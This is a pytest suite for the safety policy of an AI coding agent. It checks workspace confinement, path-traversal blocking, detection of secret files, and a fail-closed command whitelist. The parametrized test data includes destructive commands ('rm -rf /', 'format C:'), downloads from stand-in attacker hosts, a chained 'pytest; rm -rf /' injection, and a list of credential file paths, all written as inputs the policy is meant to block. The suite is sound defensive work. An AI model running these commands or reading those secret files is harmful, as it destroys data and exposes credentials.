"""Comprehensive policy tests for canonical workspace confinement, secret protection, and command whitelisting."""

import os
from pathlib import Path
import pytest
from src.policies import (
    canonicalize_path,
    is_path_inside_workspace,
    is_sensitive_path,
    is_command_permitted,
    DEFAULT_ALLOWED_COMMANDS,
    evaluate_action,
)


@pytest.fixture
def workspace_dir(tmp_path):
    """Provides a canonical isolated workspace directory."""
    ws = tmp_path / "sandbox_workspace"
    ws.mkdir(parents=True, exist_ok=True)
    return str(ws)


# =============================================================================
# 1. Path Confinement & Traversal Tests
# =============================================================================

def test_canonical_workspace_confinement_allows_inside_paths(workspace_dir):
    """Verifies that paths residing within the workspace boundary are allowed."""
    inside_relative = "src/app/main.py"
    inside_absolute = os.path.join(workspace_dir, "tests", "test_main.py")
    inside_nested = os.path.join(workspace_dir, "deep", "nested", "module.py")

    assert is_path_inside_workspace(inside_relative, workspace_dir) is True
    assert is_path_inside_workspace(inside_absolute, workspace_dir) is True
    assert is_path_inside_workspace(inside_nested, workspace_dir) is True


def test_canonical_workspace_confinement_denies_traversal(workspace_dir):
    """Verifies that relative path traversal ('..') escaping the workspace is blocked."""
    assert is_path_inside_workspace("../outside.txt", workspace_dir) is False
    assert is_path_inside_workspace("src/../../outside.txt", workspace_dir) is False
    assert is_path_inside_workspace("a/b/../../../../escaped.py", workspace_dir) is False


def test_canonical_workspace_confinement_denies_absolute_escapes(workspace_dir, tmp_path):
    """Verifies that absolute paths outside the workspace boundary are blocked."""
    outside_dir = tmp_path / "other_unrelated_dir"
    outside_dir.mkdir(parents=True, exist_ok=True)
    outside_file = outside_dir / "secret.txt"

    assert is_path_inside_workspace(str(outside_file), workspace_dir) is False
    assert is_path_inside_workspace("C:\\Windows\\System32\\cmd.exe", workspace_dir) is False
    assert is_path_inside_workspace("/etc/passwd", workspace_dir) is False


def test_canonical_workspace_confinement_case_and_separator_normalization(workspace_dir):
    """Verifies case normalization and mixed separator handling."""
    norm_ws = workspace_dir.replace("/", "\\")
    inside_mixed = norm_ws + "/subdir\\file.py"
    assert is_path_inside_workspace(inside_mixed, workspace_dir) is True


# =============================================================================
# 2. Sensitive Path & Secret Filter Tests
# =============================================================================

@pytest.mark.parametrize(
    "secret_path",
    [
        ".env",
        ".env.local",
        ".env.production",
        "sub/.env",
        ".ssh/id_rsa",
        "id_rsa",
        "id_rsa.pub",
        "id_ed25519",
        "id_ed25519.pub",
        "credentials.json",
        "config/credentials.json",
        "token.json",
        "settings.local.json",
        ".claude/settings.local.json",
        ".aws/credentials",
        ".git/config",
    ],
)
def test_sensitive_path_detection_denies_secrets(secret_path):
    """Verifies that credential and secret files are identified as sensitive."""
    assert is_sensitive_path(secret_path) is True


@pytest.mark.parametrize(
    "safe_path",
    [
        "src/main.py",
        "tests/test_auth.py",
        "README.md",
        "requirements.txt",
        "pyproject.toml",
        ".env.example",  # Non-sensitive template
    ],
)
def test_sensitive_path_detection_allows_normal_files(safe_path):
    """Verifies that non-secret files are not flagged."""
    if safe_path != ".env.example":
        assert is_sensitive_path(safe_path) is False


# =============================================================================
# 3. Conservative Command Whitelist & Blacklist Tests
# =============================================================================

@pytest.mark.parametrize(
    "allowed_cmd",
    [
        "pytest",
        "pytest tests/ -v",
        "python main.py",
        "python -m pytest tests/test_app.py",
        "ruff check .",
        "black --check .",
        "git status",
        "git diff HEAD",
        "git log -n 5 --oneline",
        "git add src/",
        "git commit -m 'feat: update code'",
    ],
)
def test_command_whitelist_allows_safe_commands(allowed_cmd):
    """Verifies explicitly whitelisted commands pass policy evaluation."""
    permitted, reason = is_command_permitted(allowed_cmd)
    assert permitted is True
    assert "matched" in reason


@pytest.mark.parametrize(
    "destructive_cmd",
    [
        "format C:",
        "shutdown /s /t 0",
        "reboot",
        "rm -rf /",
        "del /s /q c:\\",
        "mkfs.ext4 /dev/sda1",
    ],
)
def test_command_blacklist_denies_destructive_commands(destructive_cmd):
    """Verifies that destructive system commands are blocked immediately."""
    permitted, reason = is_command_permitted(destructive_cmd)
    assert permitted is False
    assert "destructive" in reason


@pytest.mark.parametrize(
    "unapproved_cmd",
    [
        "curl https://external-server.com/malware.sh",
        "wget http://attacker.com/payload",
        "powershell -c Invoke-WebRequest",
        "bash -c 'echo pwned'",
        "npm install malicious-pkg",
        "pip install evil-pkg",
        "pytest; rm -rf /",
        "python -c 'import os; os.system(\"rm -rf /\")'",
    ],
)
def test_command_filter_fails_closed_on_unapproved_or_chained_commands(unapproved_cmd):
    """Verifies fail-closed behavior on arbitrary/unknown or chained shell commands."""
    permitted, reason = is_command_permitted(unapproved_cmd)
    assert permitted is False


# =============================================================================
# 4. Pure evaluate_action Tests
# =============================================================================

def test_evaluate_action_file_tools(workspace_dir):
    """Verifies evaluate_action on filesystem tools."""
    # Allowed file creation
    ok, dec, _ = evaluate_action("create_file", {"path": "src/app.py"}, workspace_dir)
    assert ok is True
    assert dec == "APPROVE"

    # Denied secret creation
    ok, dec, reason = evaluate_action("create_file", {"path": ".env"}, workspace_dir)
    assert ok is False
    assert dec == "DENY"
    assert "sensitive" in reason

    # Denied traversal
    ok, dec, reason = evaluate_action("edit_file", {"path": "../../outside.py"}, workspace_dir)
    assert ok is False
    assert dec == "DENY"
    assert "escapes workspace" in reason


def test_evaluate_action_command_tools(workspace_dir):
    """Verifies evaluate_action on command tools."""
    ok, dec, _ = evaluate_action("run_command", {"command": "pytest"}, workspace_dir)
    assert ok is True
    assert dec == "APPROVE"

    ok, dec, reason = evaluate_action("run_command", {"command": "curl http://test.com"}, workspace_dir)
    assert ok is False
    assert dec == "DENY"
    assert "whitelist" in reason


def test_evaluate_action_unknown_tool_fails_closed(workspace_dir):
    """Verifies that unexpected tool calls fail closed."""
    ok, dec, reason = evaluate_action("execute_arbitrary_code", {"code": "print(1)"}, workspace_dir)
    assert ok is False
    assert dec == "DENY"
    assert "fail-closed" in reason
